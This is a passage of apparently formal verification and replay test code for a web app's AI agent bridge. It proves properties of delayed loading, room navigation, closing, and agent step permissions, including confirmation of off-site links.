const EVENTS=['ready','other','idle','arrive','reject','drop'];
function lateMachine(source){
  const tree=source.tree(LATER),store=fragment(source.tree('src/engine/readable.ts').statements.filter(n=>!ts.isImportDeclaration(n)),['store']).store;
  const compile=globals=>fragment(tree.statements.filter(n=>!ts.isImportDeclaration(n)),['agentOn','idle','agentLater'],globals);
  let log=[];
  const queue=[],wait=(kind,f,how)=>{queue.push(f);log.push(kind+' '+JSON.stringify(how));return 7;};
  const globals={console:{error:(...a)=>{log.push('error '+JSON.stringify(a));}}};
  const views={idle:compile({...globals,requestIdleCallback:(f,o,...more)=>wait('idle',f,[o,...more]),setTimeout:(f,...a)=>wait('timer',f,a)}),timer:compile({...globals,setTimeout:(f,...a)=>wait('timer',f,a)})};
  return {play(kind,first,events,{start,...rest}={}){
    log=[];queue.length=0;
    let n=0,pending=null;
    const room=store({id:'lobby',status:first,progress:n}),PAGE={page:1};
    const station={room:{get:room.get,subscribe:f=>{log.push('subscribe');const off=room.subscribe(f);return ()=>{log.push('unsubscribe');off();};}}};
    const load=(...a)=>{log.push('load '+a.length);pending=deferred(e=>log.push('unhandled '+e.message));return pending;};
    const module={start:start??((...a)=>{log.push('start '+(a.length===2&&a[0]===station&&a[1]===PAGE));return (...b)=>{log.push('stop '+b.length);};})};
    const drop=tried(()=>views[kind].agentLater(station,PAGE,{agent:{enabled:true,...rest}},load));
    const act={ready:()=>room.set({id:'lobby',status:'ready',progress:++n}),other:()=>room.set({id:'lobby',status:n%2?'failed':'loading',progress:++n}),
      idle:()=>queue.shift()?.(),arrive:()=>{const p=pending;pending=null;p?.settle('done',module);},reject:()=>{const p=pending;pending=null;p?.settle('failed',new Error('gone'));},drop:()=>drop()};
    for(const e of events){log.push('* '+e);const r=tried(()=>act[e]());if(typeof r==='string')log.push(r);}
    return log;
  }};
}
function expected(kind,first,events){
  const log=['subscribe'],s={heard:true,asked:false,queued:false,loading:false,over:false,running:false};
  const go=()=>{if(s.asked)return;s.asked=s.queued=true;s.heard=false;log.push('unsubscribe',kind==='idle'?'idle [{"timeout":1500}]':'timer [1]');};
  if(first==='ready')go();
  for(const e of events){
    log.push('* '+e);
    if(e==='ready'&&s.heard)go();
    if(e==='idle'&&s.queued){s.queued=false;if(!s.over){s.loading=true;log.push('load 0');}}
    if(e==='arrive'&&s.loading){s.loading=false;if(!s.over){s.running=true;log.push('start true');}}
    if(e==='reject'&&s.loading){s.loading=false;log.push('error ["The agent bridge did not start: Error: gone"]');}
    if(e==='drop'){s.over=true;s.heard=false;log.push('unsubscribe');if(s.running)log.push('stop 0');}
  }
  return log;
}
const sequences=(n,list=EVENTS)=>n?sequences(n-1,list).flatMap(s=>list.map(e=>[...s,e])):[[]];
export function agtLater(source){
  const tree=source.tree(LATER),t=new Theory('agt-later','The bridge loads once, only when the switch is on, the room is ready and the browser is idle or a short wait is over, and never after the page is dropped');
  const M=reader(t,source);
  const has=t.bool('agentGiven'),nil=t.bool('agentIsNull'),isBool=t.bool('enabledIsBoolean'),on=t.bool('enabledValue'),isText=t.bool('enabledIsText'),word=t.int('enabledText');
  const enabled=choose(isBool,Bool(on),choose(isText,text(word),object('other',{},{open:true})));
  const agent=choose(has,object('agent',{enabled}),choose(nil,NULL,UNDEFINED));
  const sw=M.run(read(tree,'agentOn'),'agentOn',scopeOf({}),[object('content',{agent})],{digest:'a68cc91d62f783433b05db265dd7ea0f31e1b4e662d4051a741c143ee9fbe771',notes:BODY+'agent is missing, null or an object, and enabled is a Boolean, a string or any other object.'});
  t.prove('The switch is on exactly when enabled is the value true, and no other value turns it on',and(clean(sw),isBoolean(sw.value),iff(truthy(sw.value),and(has,isBool,on))));

  const known=t.bool('browserHasIdleCallback'),FN=object('work',{},{open:true}),call=name=>host(name,(args,g)=>{M.emit(name,g,{args});return UNDEFINED;});
  const idle=M.run(read(tree,'idle'),'idle',scopeOf({requestIdleCallback:choose(known,call('requestIdleCallback'),UNDEFINED),setTimeout:call('setTimeout')}),[FN],{digest:'d881ceb1c3d196b361b3a2bf1bc926a433ec01563186d208e3fdec32d4babc62',notes:BODY+'typeof of an undeclared name is undefined.'});
  const [a]=effects(idle,'requestIdleCallback'),[b]=effects(idle,'setTimeout');
  t.prove('The work waits for an idle moment of at most a second and a half, or for a timer of one millisecond in a browser without idle callbacks',
    and(clean(idle),eq(count(idle,'requestIdleCallback'),ite(known,1,0)),eq(count(idle,'setTimeout'),ite(known,0,1)),
      bool(a?.args.length===2&&a.args[0]===FN&&same(Object.keys(a.args[1]?.fields??{}),['timeout'])&&a.args[1].fields.timeout.code==='1500'&&b?.args.length===2&&b.args[0]===FN&&b.args[1]?.code==='1')));

  const node=fn(tree,'agentLater'),enabledNow=t.bool('switchIsOn'),ready=t.bool('roomIsReady'),asked=t.bool('alreadyAsked'),over=t.bool('pageIsDropped'),note='The calls are the station room, the idle callback, the load and the start of the bridge, and the replays of this theory check each argument. ';
  const outer=traced(t,source,node,'agentLater','b7ba30342f1bef28af274f15dc4c475d9d0ad9df49f5e8779ebf6b51b2f2099f',note+'subscribe never calls its function during the call (emitter of src/engine/readable.ts), so stop has a value when go runs. The default loader is executed in agt-connect.',
    {guards:{'!agentOn(content)':not(enabledNow),"station.room.get().status === 'ready'":ready},acts:{nothing:/^return \(\) => \{\}/,state:/^let /,go:/^const go /,listen:/^const stop = station\.room\.subscribe\(/,now:/^go\(\)/,disposer:/^return \(\) => \{ /}});
  t.prove('With the switch off nothing is registered, and with it on the room is watched and a ready room starts at once',
    and(outer.exact(),eq(outer.did('nothing'),not(enabledNow)),eq(outer.did('listen'),enabledNow),eq(outer.did('now'),and(enabledNow,ready)),eq(outer.did('disposer'),enabledNow)));
  const functions_=node?all(node.body??node,n=>ts.isFunctionLike(n)&&!!n.body):[],find=re=>functions_.find(n=>re.test(n.getText()));
  const go=traced(t,source,node&&all(node,n=>ts.isVariableDeclaration(n)&&n.name.getText()==='go')[0]?.initializer,'agentLater.go','db4482f1ea2a7a4f20f108f6e70c5a901187d5c2f1349eed9156cb1c006674a8',note,{guards:{asked},acts:{again:/^return;/,mark:/^asked = true/,stop:/^stop\(\)/,wait:/^idle\(/}});
  t.prove('The first ready room asks for one load and stops the watch, and a later one does nothing',
    and(bool(!go.unknown.length||go.unknown.every(x=>x==='return')),eq(go.did('mark'),not(asked)),eq(go.did('stop'),not(asked)),eq(go.did('wait'),not(asked))));
  const work=traced(t,source,find(/^\(\) => \{\s*if \(!over\) load\(\)/),'agentLater.idle','db4482f1ea2a7a4f20f108f6e70c5a901187d5c2f1349eed9156cb1c006674a8',note,{guards:{'!over':not(over)},acts:{load:/^load\(\)\.then\(/}});
  t.prove('The idle work loads the bridge exactly when the page still stands',and(work.exact(),eq(work.did('load'),not(over))));
  const start=traced(t,source,find(/^\(m\) =>/),'agentLater.arrived','f7b8c59e19a79deacb6312cfdc26ec8366ffeba76fcc812290e0538f11899487',note,{guards:{'!over':not(over)},acts:{start:/^drop = m\.start\(station, page\)/}});
  t.prove('An arrived bridge starts exactly when the page still stands',and(start.exact(),eq(start.did('start'),not(over))));
  const roomIs=traced(t,source,find(/^\(room\) =>/),'agentLater.room','a9a5d4223abbdda089d0b6aaae149173e2d0eade996240d427897554c2e8e9fb',note,{guards:{"room.status === 'ready'":ready},acts:{go:/^go\(\)/}});
  t.prove('A change of the room starts the bridge exactly when the room is ready',and(roomIs.exact(),eq(roomIs.did('go'),ready)));
  const end=traced(t,source,find(/^\(\) => \{ over = true/),'agentLater.drop','db4482f1ea2a7a4f20f108f6e70c5a901187d5c2f1349eed9156cb1c006674a8',note,{acts:{over:/^over = true/,stop:/^stop\(\)/,drop:/^drop\?\.\(\)/}});
  t.prove('Dropping the page closes the way for a load, ends the watch and then drops a running bridge',and(end.exact(),occurred({did:end.did},'over stop drop')));
  const REASON=object('reason',{},{open:true}),failed=find(/^\(e: unknown\) =>/)??find(/console\.error/);
  const report=M.run(failed,'agentLater.failed',scopeOf({console:object('console',{error:host('error',(args,g)=>{M.emit('error',g,{args});return UNDEFINED;})}),String:host('String',([x])=>object('text of',{},{open:true,of:x}))}),[REASON],
    {notes:BODY+'String gives the text of any reason; a reason without a text form is outside the model.'});
  t.prove('A bridge that did not load or start is reported on the console with its reason, and nothing else happens',and(clean(report),only(report,'error'),bool(effects(report,'error').length===1&&effects(report,'error')[0].args.length===1),shape(effects(report,'error')[0]?.args[0],v=>template(v,'The agent bridge did not start: ',x=>x.name==='text of'&&x.of===REASON))));
  replayed(source,t,find(/^\(\) => \{\}$/),'agentLater.off','body','The function has an empty body, so it returns undefined and does nothing. The replays run it.');

  const {play}=lateMachine(source),off=['ready','loading'].flatMap(f=>['idle','timer'].flatMap(k=>[false,'true',1,null,undefined,{}].map(v=>play(k,f,['ready','idle','arrive','drop','drop'],{enabled:v}).filter(l=>!l.startsWith('*')).length)));
  t.prove('Without the value true the page registers nothing, loads nothing and can still be dropped',bool(off.every(n=>n===0)));
  const lists=sequences(6),short=sequences(4),differs=[];
  for(const [kind,first,list] of [['idle','loading',lists],['idle','ready',lists],['timer','loading',short],['timer','ready',short]])
    for(const events of list){if(!same(play(kind,first,events),expected(kind,first,events))){differs.push([kind,first,...events].join(' '));if(differs.length>3)break;}}
  const count_=(log,what)=>log.filter(l=>l.startsWith(what)).length;
  t.prove('In every order of up to six events the page loads and starts the bridge as the rules say, step by step',bool(!differs.length));
  const late=play('idle','ready',['idle','drop','arrive']),twice=play('idle','ready',['idle','arrive','drop','drop']),lost=play('idle','ready',['idle','reject','ready','idle']);
  t.prove('A bridge that arrives after the drop never starts, and a failed load is only reported',
    bool(!count_(late,'start')&&count_(lost,'error')===1&&count_(lost,'load')===1&&!count_(lost,'unhandled')&&count_(twice,'stop')===2));
  const fallen=play('idle','ready',['idle','arrive','ready','idle','drop'],{start:()=>{throw new Error('refused');}}).filter(l=>!l.startsWith('*'));
  t.prove('A bridge whose start throws is reported like one that did not load, is not started again, and leaves no rejection that would take the station down',
    bool(same(fallen,['subscribe','unsubscribe','idle [{"timeout":1500}]','load 0','error ["The agent bridge did not start: Error: refused"]','unsubscribe'])));
  t.facts={events:EVENTS,sequences:2*lists.length+2*short.length,differs};
  return t;
}

export function agtStation(source){
  const tree=source.tree(AGENT),t=new Theory('agt-station','The station shows an agent its rooms in order, enters only a room that exists, and says so when a close did not work');
  const M=reader(t,source);
  const opaque=(name,more={})=>object(name,{},{open:true,...more}),given=t.bool('roomsGiven');
  const mapped=(name,out)=>object(name,{map:host('map',(args,g)=>{M.emit('map',g,{args,of:name});return out;})});
  const IDS=opaque('ids'),ITEMS=opaque('items'),LIST=opaque('list');
  const lists='The list is any list: the callback is applied to each of its elements in order. A missing list counts as an empty one. ';
  const mapping=(name,node,args,env,out,digest)=>{
    const r=M.run(node,name,env,args,{digest,notes:BODY+lists}),cb=effects(r,'map')[0]?.args[0];
    return {r,cb,holds:and(clean(r),bool(effects(r,'map').length===1),shape(r.value,v=>v===out?'true':v?.sort==='List'&&v.size==='0'?not(given):false),implies(given,shape(r.value,v=>v===out)))};
  };
  const ROOM={id:opaque('room id'),label:opaque('room label')},one=object('room',ROOM),rowsOf=out=>choose(given,mapped('rooms',out),UNDEFINED);
  const ids=mapping('ids',read(tree,'ids'),[object('options',{rooms:rowsOf(IDS)})],scopeOf({}),IDS,'45c96ce52ec90f488d372e98315ad21be139b56d2466473f0ceed94fb900d5d2'),idOf=M.run(ids.cb?.node,'ids.id',ids.cb?.env,[one],{notes:BODY+lists});
  t.prove('The room ids are the ids of the given rooms in their order, or none without rooms',and(ids.holds,clean(idOf),bool(idOf.value===ROOM.id)));

  const call=all(tree,n=>ts.isCallExpression(n)&&n.expression.getText()==='definePrimitive')[0],parts=call?.arguments[0]?.properties??[];
  const part=(k,from=parts)=>from.find(p=>p.name?.getText()===k)?.initializer;
  const hasValue=t.bool('valueGiven'),value=t.int('valueText'),OPTIONS=object('options',{value:text(value,{present:hasValue,nil:t.bool('valueIsNull')})});
  const idsHost=host('ids',([o])=>o===OPTIONS?IDS:UNDEFINED);
  const views=[['state','48dce7ee91ba528482a54a6bd21a16deb7b6df00fa2846b2942e7736d533033b'],['sync','3ab7934f6c9f35c326d29bef641199dcabfabc5048cc378f6a004a74e2b33db0']].map(([k,digest])=>[k,M.run(part(k),'stationRooms.'+k,scopeOf({ids:idsHost}),[OPTIONS],{digest,notes:BODY+'The UI SDK calls state once and sync after each change of the options.'})]);
  t.prove('The component shows the room of its options, or null without one, and the ids of its rooms, at first and after each change',
    and(...views.flatMap(([,r])=>[clean(r),bool(r.value?.sort==='Record'&&same(Object.keys(r.value.fields).sort(),['items','value'])&&r.value.fields.items===IDS),
      ...(r.value?.fields?.value?[iff(isNull(r.value.fields.value),not(hasValue)),implies(hasValue,shape(r.value.fields.value,v=>eq(v.code,value)))]:[])])));

  const enterGiven=t.bool('enterHandlerGiven'),closeGiven=t.bool('closeHandlerGiven'),exists=t.bool('someRoomHasTheId'),ID=text(t.int('askedId'));
  const spyHost=(name,out=UNDEFINED)=>host(name,(args,g)=>{M.emit(name,g,{args});return out;});
  const ROOMS=object('rooms',{some:host('some',(args,g)=>{M.emit('some',g,{args});return Bool(exists);}),map:host('map',(args,g)=>{M.emit('map',g,{args});return ITEMS;})});
  const OPTS=object('options',{rooms:choose(given,ROOMS,UNDEFINED),onEnter:choose(enterGiven,spyHost('onEnter'),UNDEFINED),onClose:choose(closeGiven,spyHost('onClose'),UNDEFINED)});
  const CONTEXT=object('context',{options:host('options',()=>OPTS)});
  const api=M.run(part('api'),'stationRooms.api',scopeOf({}),[CONTEXT],{digest:'5b9368ed3e432a1e26b873ec509070ccd6209927a9c8138922be81a1849bc4d7',notes:BODY+'context.options gives the current options at each call.'}),F=k=>api.value?.fields?.[k];
  const options=read_(part('api'),'opts'),opts=M.run(options,'stationRooms.opts',scopeOf({context:CONTEXT}),[],{notes:BODY});
  const enter=M.run(F('enter')?.node,'stationRooms.enter',F('enter')?.env,[ID],{notes:BODY+'The id is any string. An id of another type equals no room id and is refused in the same way.'});
  const some=effects(enter,'some')[0]?.args[0],roomId=t.int('roomIdText'),match=M.run(some?.node,'stationRooms.enter.match',some?.env,[object('room',{id:text(roomId)})],{notes:BODY+'some holds when the callback holds for an element of the list.'});
  const known=and(given,exists);
  t.prove('A room is known exactly when a room of the current list has the very id',and(clean(match,opts),bool(opts.value===OPTS&&effects(enter,'some').length===1),iff(truthy(match.value),eq(roomId,ID.code))));
  t.prove('Entering a known room reports its id once to the page, and an unknown room throws and reports nothing',
    and(bool(!enter.unmodelled.length&&effects(enter,'onEnter').length===1&&effects(enter,'onEnter')[0].args.length===1&&effects(enter,'onEnter')[0].args[0]===ID),
      iff(M.throws(enter),not(known)),eq(count(enter,'onEnter'),ite(and(known,enterGiven),1,0)),only(enter,'some','onEnter')));
  t.prove('The refusal names the room that the agent asked for',and(bool(enter.thrown.length===1),shape(enter.thrown[0]?.words,v=>template(v,'The station has no room "',x=>x===ID,'".'))));
  const close=M.run(F('close')?.node,'stationRooms.close',F('close')?.env,[],{notes:BODY});
  t.prove('Closing asks the page once to close what is open',and(clean(close),only(close,'onClose'),eq(count(close,'onClose'),ite(closeGiven,1,0)),bool(effects(close,'onClose')[0]?.args.length===0)));
  const items=M.run(F('items')?.node,'stationRooms.items',F('items')?.env,[],{notes:BODY+lists}),row=effects(items,'map')[0]?.args[0],item=M.run(row?.node,'stationRooms.items.item',row?.env,[one],{notes:BODY+lists});
  t.prove('An agent sees each room as its id and its label, in the order of the list',
    and(clean(items,item),implies(given,shape(items.value,v=>v===ITEMS)),implies(not(given),shape(items.value,v=>v?.sort==='List'&&v.size==='0')),
      bool(item.value?.sort==='Record'&&same(Object.keys(item.value.fields).sort(),['label','value'])&&item.value.fields.value===ROOM.id&&item.value.fields.label===ROOM.label)));
  const shown=M.run(part('items',part('agent')?.properties),'stationRooms.agent.items',scopeOf({}),[object('api',{items:host('items',()=>ITEMS)})],{digest:'4e35724ec39f14af0865a28c2f29ee8535ac899fdde543569dbec526ae2db0f8',notes:BODY});
  const ROOT=opaque('root slot'),slots=M.run(part('slots'),'stationRooms.slots',scopeOf({}),[host('slot',(args,g)=>{M.emit('slot',g,{args});return ROOT;})],{digest:'98d3de1c1e678ed8e3a7b069d85bcbd238202b39002961556c747283aa78098c',notes:BODY});
  const attrs=effects(slots,'slot')[0]?.args[0]?.fields?.attrs,shownAttrs=M.run(attrs?.node,'stationRooms.slots.attrs',attrs?.env,[],{notes:BODY});
  const declared=tried(()=>fragment(tree.statements.filter(n=>/^(const ids|export const (stationRooms|STATION_REF|AGENT_GLOBAL))\b/.test(n.getText())),['stationRooms','STATION_REF','AGENT_GLOBAL'],{definePrimitive:x=>x}));
  const def=declared.stationRooms;
  t.prove('The component declares the two actions of the policy for the station and no other, and an item list that a closed station still shows',
    and(clean(shown),bool(shown.value===ITEMS&&same(def?.agent?.actions,PERMITTED.filter(([c])=>c==='station').map(([,a])=>a))&&def?.agent?.closed===true&&same(Object.keys(def?.agent??{}).sort(),['actions','closed','items'])&&def?.name==='station'&&declared.STATION_REF==='station'&&declared.AGENT_GLOBAL==='stationAgent')));
  t.prove('The room of the component belongs to the page, and both reports are callbacks',bool(same(def?.controlled,['value'])&&same(def?.options,{value:'string',rooms:'value',onEnter:'callback',onClose:'callback'})));
  t.prove('The element of the station has one attribute that names it for the tests and nothing that a screen reader meets',
    and(clean(slots,shownAttrs),bool(same(Object.keys(slots.value?.fields??{}),['root'])&&slots.value.fields.root===ROOT&&same(Object.keys(shownAttrs.value?.fields??{}),['data-agent-station'])&&shownAttrs.value.fields['data-agent-station'].value==='')));

  const NAV=opaque('nav'),ENTRIES=mapped('entries',LIST),PAGE=object('page',{content:object('content',{rooms:opaque('all rooms')}),enter:spyHost('page.enter')});
  const current=t.int('roomNow'),room=object('room now',{id:text(current)}),shownRoom=object('room that the page follows',{id:text(t.int('roomFollowed'))}),roomStore=object('station.room',{get:host('get',()=>room)}),HERE=object('station',{room:roomStore});
  const scope=scopeOf({Object:object('Object',{entries:host('entries',([x])=>x===PAGE.props.content.props.rooms?ENTRIES:opaque('other'))}),follow:host('follow',([x])=>x===roomStore?host('room',()=>shownRoom):UNDEFINED),closeOpen:spyHost('closeOpen')});
  const make=M.run(fn(tree,'rooms'),'rooms',scope,[HERE,PAGE],{digest:'e9042881f6c7c236307551d042d668c6ec49c23e7a048567faf08a0572e875c6',notes:BODY+'Object.entries gives the rooms of content.json in the order of the file. follow is proved in proofs/appState.mjs: its result reads the current room.'});
  const pair=effects(make,'map')[0]?.args[0],label=M.run(pair?.node,'rooms.item',pair?.env,[{sort:'Tuple',items:[ROOM.id,object('text',{nav:NAV})]}],{notes:BODY+lists});
  t.prove('The rooms of the station are all rooms of the content, each with its id and its name in the navigation',
    and(clean(make,label),bool(effects(make,'map').length===1&&effects(make,'map')[0].of==='entries'&&same(Object.keys(label.value?.fields??{}).sort(),['id','label'])&&label.value.fields.id===ROOM.id&&label.value.fields.label===NAV)));
  const view=M.run(make.value?.node,'rooms.view',make.value?.env,[],{notes:BODY+'Solid renders the component and keeps its properties live.'}),props=view.value?.attrs??{};
  t.prove('The component gets the room that the page follows, the whole list and the two callbacks',
    and(clean(view),bool(view.value?.tag==='StationRooms'&&same(Object.keys(props).sort(),['onClose','onEnter','rooms','value'])&&props.rooms===LIST&&props.value===shownRoom.props.id)));
  const go=M.run(props.onEnter?.node,'rooms.onEnter',props.onEnter?.env,[ID],{notes:BODY}),shut=M.run(props.onClose?.node,'rooms.onClose',props.onClose?.env,[],{notes:BODY});
  t.prove('Entering another room calls the page once with that room, and entering the current room does nothing',
    and(clean(go),only(go,'page.enter'),eq(count(go,'page.enter'),ite(eq(ID.code,current),0,1)),bool(effects(go,'page.enter')[0]?.args.length===1&&effects(go,'page.enter')[0].args[0]===ID)));
  t.prove('A close of the component closes what is open in this station',and(clean(shut),bool(effects(shut,'closeOpen').length===1&&effects(shut,'closeOpen')[0].args[0]===HERE)));
  t.facts={declared:def?{name:def.name,actions:def.agent?.actions,options:def.options}:null};
  return t;
}
const read_=(node,name)=>node&&all(node,n=>ts.isVariableDeclaration(n)&&n.name.getText()===name)[0]?.initializer;

export function agtClose(source){
  const tree=source.tree(AGENT),t=new Theory('agt-close','A close succeeds only when something was open and is closed afterwards');
  const M=reader(t,source),L=s=>M.lits.code(s);
  const [state,after,pick,next]=['readerState','readerStateAfter','pickBefore','pickAfter'].map(n=>t.int(n)),[some,left]=['somethingInspected','somethingInspectedAfter'].map(n=>t.bool(n));
  const later=name=>effects(M.trace,name).length>0,act=name=>host(name,(args,g)=>{M.emit(name,g,{args});return UNDEFINED;});
  const focus=(has,code)=>choose(has,object('focused',{pick:text(code)}),NULL);
  const station=object('station',{reader:object('reader',{get:host('get',()=>object('reading',{state:text(later('closeReader')?after:state)}))}),closeReader:act('closeReader'),
    focused:object('focused',{get:host('get',()=>later('back')?focus(left,next):focus(some,pick))}),back:act('back')});
  const r=M.run(fn(tree,'closeOpen'),'closeOpen',scopeOf({}),[station],{digest:'a571f4fedf9c305f546fb313e6306451e91aee9061c18fd4b26a74809d168d85',notes:BODY+'The reader and the inspected thing are read again after the call that closes them, and the model gives them any value then. closeReader and back do not throw.'});
  const open=ne(state,L('closed')),stays=ne(after,L('closed')),same_=and(left,eq(next,pick)),said=words=>union(...r.thrown.filter(e=>e.words?.value===words).map(e=>e.pc));
  const modelled=bool(!r.unmodelled.length&&r.thrown.length===3);
  t.prove('An open reading is closed first, and nothing else is touched then',and(modelled,eq(count(r,'closeReader'),ite(open,1,0)),eq(count(r,'back'),ite(and(not(open),some),1,0)),only(r,'closeReader','back')));
  t.prove('A close without an error means that something was open and is closed now',and(modelled,implies(not(M.throws(r)),or(and(open,not(stays)),and(not(open),some,not(same_))))));
  t.prove('A close fails with the reason exactly when the reading stays open, nothing is open, or the same thing stays inspected',
    and(modelled,eq(said('The reading did not close.'),and(open,stays)),eq(said('Nothing is open to close.'),and(not(open),not(some))),eq(said('The inspect bar did not close.'),and(not(open),some,same_)),
      iff(M.throws(r),or(and(open,stays),and(not(open),or(not(some),same_))))));
  t.facts={messages:r.thrown.map(e=>e.words?.value??null)};
  return t;
}

const LINKS='<main><a href="//evil.test/a">x</a><a href="/blog/">y</a></main>',MARK='data-agent-confirm';
const marksOf=p=>p.w.document.querySelectorAll('a').map(a=>a.getAttribute(MARK));
const link=(p,href)=>{const a=p.w.document.createElement('a');p.w.step(()=>{a.setAttribute('href',href);p.w.document.body.append(a);});return a;};
const button=(p,label,html,run=()=>{},more)=>p.show(web=>web.createComponent(more?p.w.sdk('@ui-sdk/solid/button').Button:p.w.load('src/app/ui/Button.tsx').Button,{onClick:run,children:label,...more}),html);
const press=(p,label,use,args=[])=>p.act([{ref:label,action:'press',args}],use);
function startIn(source,kind){
  let asked=0;
  const p=bridgePage(source,{mcp:true,html:'<div id="page"></div>',reply:w=>{
    if(++asked===(kind==='second'?2:1)&&['throws','second'].includes(kind))throw new Error('not here');
    return kind==='void'?undefined:kind==='refused'?w.Promise.reject(Object.assign(new Error('no'),{name:'NotAllowedError'})):w.Promise.resolve();
  }}),{w,station,fake,page}=p,boot=source.tree(BOOT),said=[];
  const fail=fn(boot,'fail'),listener=all(boot,n=>ts.isExpressionStatement(n)&&n.expression.getText().startsWith("addEventListener('unhandledrejection'"))[0];
  source.record('Failure of a promise that nobody handles '+kind,[fail,listener]);
  const plain=w.load('src/app/shell/plain.ts');
  station.setActive=on=>{said.push('station '+(on?'on':'off'));};
  w.window.stationPlain=why=>{said.push('reading page '+why);};
  fragment([fail,listener],[],{failed:false,document:w.document,window:w.window,addEventListener:w.window.addEventListener,console:{error:m=>{said.push('error '+m);}},st:station,layer:{fail(){said.push('page layer fails');}},
    readerPort:{finishJump(){}},cancelEntry(){},keepPassage(){},failureWords:plain.failureWords,showFailure:plain.showFailure,coverFailure:plain.coverFailure});
  let stop;
  w.step(()=>{fake.values.room.set({id:'lobby',status:'ready',progress:1,label:''});stop=w.load(LATER).agentLater(station,page,{agent:{enabled:true}});});
  w.advance(20);
  const there=()=>({global:'stationAgent' in w.window,tools:p.tools.map(x=>x.tool.name),elements:w.document.querySelectorAll('[data-agent-station]').length}),open=there();
  w.step(()=>stop?.());w.settle();
  return {said,errors:[...w.errors],warned:w.log.filter(([k])=>k==='warn').length,open,left:there()};
}
export function agtConnect(source){
  const tree=source.tree(AGENT),t=new Theory('agt-connect','The bridge marks the page before an agent can reach it, follows each new link, and takes its parts away when the page is dropped');
  const M=reader(t,source),opaque=name=>object(name,{},{open:true}),call=(name,out=UNDEFINED)=>host(name,(args,g)=>{M.emit(name,g,{args});return out;});
  pinImports(source,tree,'Imports of the agent bridge','a5e4a409362525aaa4403b6b0b1ffa6fe10bffe0a6cdb46f7a1333ad88afa6e6');
  const WORDS=opaque('words'),ANSWER=opaque('answer'),STEP=opaque('step'),VERDICT=opaque('verdict'),DOCUMENT=opaque('document'),HREF=opaque('address now'),ASK=opaque('ask'),STATION=opaque('station'),PAGE=opaque('page'),DROP=opaque('drop');
  const person=M.run(read(tree,'askPerson'),'askPerson',scopeOf({nativeConfirm:call('confirm',ANSWER)}),[WORDS],{digest:'fb009026581067da404700407338c820ee13ff3503196c5275b1ef23ed239cfb',notes:BODY+'nativeConfirm is window.confirm bound to the window when the module loads. The replays of this theory run it.'});
  t.prove('The person answers the exact question, once, and the answer passes on unchanged',and(clean(person),bool(person.value===ANSWER&&effects(person,'confirm').length===1&&effects(person,'confirm')[0].args.length===1&&effects(person,'confirm')[0].args[0]===WORDS)));
  const has=t.bool('modelContextGiven'),isFn=t.bool('registerToolIsFunction'),isText=t.bool('registerToolIsText');
  const web=M.run(read(tree,'hasWebMcp'),'hasWebMcp',scopeOf({document:object('document',{modelContext:choose(has,object('modelContext',{registerTool:choose(isFn,call('registerTool'),choose(isText,text(t.int('registerToolText')),UNDEFINED))}),UNDEFINED)})}),[],{digest:'e4009096fe5734e51f2b4da062bb4887ebd511ec8e60624f50733451e6a00dd7',notes:BODY});
  t.prove('The tools for a browser agent are registered exactly when the browser has a function for it',and(clean(web),isBoolean(web.value),iff(truthy(web.value),and(has,isFn))));
  const begin=M.run(read(tree,'start'),'start',scopeOf({connect:call('connect',DROP)}),[STATION,PAGE],{digest:'c8230c366eb0104a6d18fe161fc8d08b69294bf39e9baf2aece49c4051994a7d',notes:BODY});
  t.prove('The start of the bridge connects this station and this page, asks with the dialog of the browser, and gives the drop back',and(clean(begin),bool(begin.value===DROP&&effects(begin,'connect').length===1&&effects(begin,'connect')[0].args.length===2&&effects(begin,'connect')[0].args[0]===STATION&&effects(begin,'connect')[0].args[1]===PAGE)));

  const node=fn(tree,'connect'),inside=scopeOf({document:DOCUMENT,location:object('location',{href:HREF}),ask:ASK,markOffSite:call('markOffSite'),decide:call('decide',VERDICT),permitted:call('permitted',VERDICT)});
  const LIVE=BODY+'location.href is read when the function runs, not when the bridge starts. ';
  const mark=M.run(read_(node,'mark'),'connect.mark',inside,[],{notes:LIVE});
  t.prove('Each marking looks at the whole document with the address of that moment',and(clean(mark),only(mark,'markOffSite'),bool(effects(mark,'markOffSite').length===1&&effects(mark,'markOffSite')[0].args.length===2&&effects(mark,'markOffSite')[0].args[0]===DOCUMENT&&effects(mark,'markOffSite')[0].args[1]===HREF)));
  const allows=node?all(node,n=>ts.isPropertyAssignment(n)&&n.name.getText()==='allow').map(n=>n.initializer):[];
  const own=M.run(allows[0],'connect.allow',inside,[STEP],{notes:LIVE+'decide is proved in agt-decide.'}),caller=M.run(allows[1],'connect.toolsAllow',inside,[STEP],{notes:LIVE+'permitted is proved in agt-decide.'});
  t.prove('Each step is decided on its own with the address of that moment and the person of this bridge',and(clean(own),only(own,'decide'),bool(own.value===VERDICT&&effects(own,'decide').length===1&&effects(own,'decide')[0].args.length===3&&[STEP,HREF,ASK].every((x,i)=>effects(own,'decide')[0].args[i]===x))));
  t.prove('A step of a browser agent must also be on the list',and(clean(caller),only(caller,'permitted'),bool(allows.length===2&&caller.value===VERDICT&&effects(caller,'permitted').length===1&&effects(caller,'permitted')[0].args.length===1&&effects(caller,'permitted')[0].args[0]===STEP)));
  replayed(source,t,node&&all(node,n=>ts.isArrowFunction(n)&&/^\(\) => \{\}$/.test(n.getText()))[0],'connect.noTools','body','The function has an empty body, so the drop of a page without browser tools has nothing to remove. The replays run it.');
  const offers=t.bool('browserOffersTools'),refuses=t.bool('registrationThrows');
  const order=traced(t,source,node,'connect','fc51642d4632037474df89e5c05faaece619bf1784931ea54ddd8cdac6aaa981',SDK+'The replays of this theory check every argument and effect of these statements. The registration of the tools may throw.',
    {guards:{'hasWebMcp()':offers},step:(key,f,n,pc)=>key==='tools'?f.mayThrow(n,pc,refuses,'refused registration'):undefined,acts:{host:/^const host = /,size:/^host\.style\.cssText = /,append:/^document\.body\.append\(host\)/,render:/^const dispose = render\(/,mark:/^const mark = /,observer:/^const marks = new MutationObserver\(/,observe:/^marks\.observe\(/,first:/^mark\(\)/,agent:/^const agent = createAgent\(/,none:/^let unregister = \(\) => \{\}/,tools:/^unregister = registerTools\(/,warning:/^console\.warn\(/,global:/^Object\.assign\(window/,drop:/^return \(\) => \{/}});
  t.prove('The page is watched and marked before the agent exists, and the agent is shown to the page last',order.exact());
  t.prove('After a registration of the tools that throws the bridge warns once, and in every case it shows the agent to the page and gives the drop back',
    and(order.exact(),eq(order.did('tools'),offers),eq(order.did('warning'),and(offers,refuses)),occurred({did:order.did},'global drop'),not(order.end?.fail??'true')));
